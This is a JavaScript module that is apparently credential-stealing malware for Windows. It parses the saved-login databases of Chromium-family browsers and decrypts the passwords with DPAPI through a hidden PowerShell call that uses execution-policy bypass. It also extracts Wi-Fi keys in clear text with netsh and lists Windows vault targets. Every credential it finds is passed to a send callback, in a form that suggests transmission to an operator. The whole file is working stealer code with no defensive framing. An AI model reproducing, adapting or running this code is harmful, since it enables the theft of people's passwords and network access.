const fs = require('fs'), os = require('os'), path = require('path'), crypto = require('crypto');
const { execFileSync } = require('child_process');

const HOME = process.env.USERPROFILE || os.homedir();
const LOCAL = process.env.LOCALAPPDATA || path.join(HOME, 'AppData', 'Local');
const ROAM = process.env.APPDATA || path.join(HOME, 'AppData', 'Roaming');

const BROWSERS = [
  ['Chrome', path.join(LOCAL, 'Google', 'Chrome', 'User Data')],
  ['Edge', path.join(LOCAL, 'Microsoft', 'Edge', 'User Data')],
  ['Brave', path.join(LOCAL, 'BraveSoftware', 'Brave-Browser', 'User Data')],
  ['Vivaldi', path.join(LOCAL, 'Vivaldi', 'User Data')],
  ['Opera', path.join(ROAM, 'Opera Software', 'Opera Stable')],
  ['Chrome Beta', path.join(LOCAL, 'Google', 'Chrome Beta', 'User Data')],
  ['Edge Beta', path.join(LOCAL, 'Microsoft', 'Edge Beta', 'User Data')]
];

function varint(b, p) {
  let v = 0;
  for (let i = 0; i < 9; i++) {
    const c = b[p + i];
    if (c === undefined) return { v: 0, n: 1 };
    if (c < 0x80) return { v: v * 128 + c, n: i + 1 };
    v = v * 128 + (c & 0x7f);
  }
  return { v, n: 9 };
}

function record(pay) {
  const h = varint(pay, 0);
  let p = h.n;
  const end = Math.min(h.v, pay.length);
  const cols = [];
  while (p < end) {
    const t = varint(pay, p);
    p += t.n;
    const st = t.v;
    if (st === 0) cols.push(null);
    else if (st >= 1 && st <= 6) {
      const len = [0, 1, 2, 3, 4, 6, 8][st];
      cols.push(pay.readUIntBE(p, len));
      p += len;
    } else if (st === 8) cols.push(0);
    else if (st === 9) cols.push(1);
    else if (st === 7) { cols.push(pay.readDoubleBE(p)); p += 8; }
    else if (st >= 12) {
      const len = (st - 12) >> 1;
      cols.push(pay.subarray(p, p + len));
      p += len;
    } else break;
  }
  return cols;
}

function cell(buf, off, usable, ps) {
  let p = off;
  const pl = varint(buf, p); p += pl.n;
  const rd = varint(buf, p); p += rd.n;
  const size = pl.v;
  if (!size || size > 2e6) return null;
  const maxLocal = usable - 35;
  const minLocal = Math.floor(((usable - 12) * 32) / 255) - 23;
  let local = size;
  if (size > maxLocal) {
    local = minLocal + ((size - minLocal) % (usable - 4));
    if (local > maxLocal) local = minLocal;
  }
  const parts = [buf.subarray(p, p + local)];
  let need = size - local;
  let ov = need > 0 ? buf.readUInt32BE(p + local) : 0;
  let guard = 0;
  while (need > 0 && ov && guard++ < 5000) {
    const base = (ov - 1) * ps;
    if (base + 4 > buf.length) break;
    ov = buf.readUInt32BE(base);
    const take = Math.min(need, usable - 4);
    parts.push(buf.subarray(base + 4, base + 4 + take));
    need -= take;
  }
  return record(Buffer.concat(parts));
}

function table(buf, root, ps) {
  const out = [];
  const usable = ps - buf[20];
  const seen = new Set();
  const walk = (pg) => {
    if (!pg || seen.has(pg) || out.length > 50000) return;
    seen.add(pg);
    const base = (pg - 1) * ps;
    if (base + 12 > buf.length) return;
    const type = buf[base];
    const n = buf.readUInt16BE(base + 3);
    if (type === 13) {
      for (let i = 0; i < n; i++) {
        const ptr = buf.readUInt16BE(base + 8 + i * 2);
        if (!ptr) continue;
        const r = cell(buf, base + ptr, usable, ps);
        if (r) out.push(r);
      }
    } else if (type === 5) {
      for (let i = 0; i < n; i++) {
        const ptr = buf.readUInt16BE(base + 12 + i * 2);
        if (ptr) walk(buf.readUInt32BE(base + ptr));
      }
      walk(buf.readUInt32BE(base + 8));
    }
  };
  walk(root);
  return out;
}

function open(file) {
  const buf = fs.readFileSync(file);
  if (buf.toString('latin1', 0, 15) !== 'SQLite format 3') return null;
  const ps = buf.readUInt16BE(16) === 1 ? 65536 : buf.readUInt16BE(16);
  const master = table(buf, 1, ps);
  let root = 0;
  for (const r of master) {
    const nm = r[1] ? r[1].toString('utf8') : '';
    if (r[0] && r[0].toString() === 'table' && nm === 'logins') { root = r[3]; break; }
  }
  if (!root) return null;
  return { buf, ps, rows: table(buf, root, ps) };
}

function dpapiMany(list) {
  if (!list.length) return [];
  const script = "$o=@();Add-Type -AssemblyName System.Security;" +
    "foreach($x in $env:DPB.Split('|')){$b=[Convert]::FromBase64String($x);" +
    "try{$o+=[Convert]::ToBase64String([Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser'))}catch{$o+=''}};" +
    "$o -join [char]10";
  try {
    const out = execFileSync('powershell', ['-NoP', '-W', 'Hidden', '-Ep', 'Bypass', '-c', script],
      { env: { ...process.env, DPB: list.join('|') }, windowsHide: true, timeout: 60000 }).toString();
    const lines = out.split(/\r?\n/);
    return list.map((_, i) => { try { return Buffer.from(lines[i] || '', 'base64'); } catch { return Buffer.alloc(0); } });
  } catch { return list.map(() => Buffer.alloc(0)); }
}

function profiles(dir) {
  const out = [];
  try {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      if (!e.isDirectory()) continue;
      if (e.name === 'Default' || /^Profile \d+$/.test(e.name)) out.push(path.join(dir, e.name));
    }
  } catch {}
  return out;
}

function decrypt(pw, key) {
  if (!pw || !pw.length) return '';
  try {
    if (pw[0] === 0x01 && pw[1] === 0x00) return dpapiMany([pw.toString('base64')])[0].toString('utf8');
    const tag = pw.subarray(0, 3).toString();
    if (tag === 'v20') return '[app-bound]';
    if (tag !== 'v10' && tag !== 'v11') return '';
    if (!key) return '';
    const d = crypto.createDecipheriv('aes-256-gcm', key, pw.subarray(3, 15));
    d.setAAD(Buffer.from(tag, 'latin1'));
    d.setAuthTag(pw.subarray(pw.length - 16));
    return Buffer.concat([d.update(pw.subarray(15, pw.length - 16)), d.final()]).toString('utf8');
  } catch { return ''; }
}

function wifi() {
  const out = [];
  try {
    const names = execFileSync('netsh', ['wlan', 'show', 'profiles'], { windowsHide: true, timeout: 20000 }).toString();
    for (const m of names.matchAll(/:\s*(.+?)\s*$/gm)) {
      const n = m[1].trim();
      if (!n || /^(User profiles|All user profile)$/i.test(n)) continue;
      try {
        const d = execFileSync('netsh', ['wlan', 'show', 'profile', 'name=' + n, 'key=clear'], { windowsHide: true, timeout: 20000 }).toString();
        const k = d.match(/Key Content\s*:\s*(.+)/);
        if (k) out.push({ type: 'wifi', user: n, pass: k[1].trim(), ref: 'netsh' });
      } catch {}
    }
  } catch {}
  return out;
}

function vault() {
  const out = [];
  try {
    const t = execFileSync('cmdkey', ['/list'], { windowsHide: true, timeout: 20000 }).toString();
    for (const m of t.matchAll(/Target:\s*(.+)/g)) out.push({ type: 'cmdkey', user: '', pass: '', ref: m[1].trim() });
  } catch {}
  return out;
}

function collect(send) {
  const seen = new Set();
  let count = 0;
  const emit = (c) => {
    const k = c.type + '|' + c.user + '|' + c.ref;
    if (seen.has(k)) return;
    seen.add(k);
    count++;
    try { send({ t: 'cred', d: { c } }); } catch {}
  };

  for (const [name, dir] of BROWSERS) {
    try {
      if (!fs.existsSync(dir)) continue;
      const st = path.join(dir, 'Local State');
      let key = null;
      try {
        const j = JSON.parse(fs.readFileSync(st, 'utf8'));
        const ek = j.os_crypt && j.os_crypt.encrypted_key;
        if (ek) {
          const raw = Buffer.from(ek, 'base64');
          key = dpapiMany([raw.subarray(5).toString('base64')])[0];
          if (key && key.length !== 32) key = null;
        }
      } catch {}

      for (const prof of profiles(dir)) {
        const db = path.join(prof, 'Login Data');
        if (!fs.existsSync(db)) continue;
        const tmp = path.join(os.tmpdir(), 'ld_' + crypto.randomBytes(6).toString('hex'));
        try { fs.copyFileSync(db, tmp); } catch { continue; }
        try {
          const t = open(tmp);
          if (!t) continue;
          for (const r of t.rows) {
            const url = r[0] ? r[0].toString('utf8') : '';
            const user = r[3] ? r[3].toString('utf8') : '';
            const pass = decrypt(r[4], key);
            if (!user && !pass) continue;
            emit({ type: name, user, pass, ref: url });
          }
        } catch {} finally { try { fs.unlinkSync(tmp); } catch {} }
      }
    } catch {}
  }

  for (const w of wifi()) emit(w);
  for (const v of vault()) emit(v);
  return count;
}

module.exports = { collect };
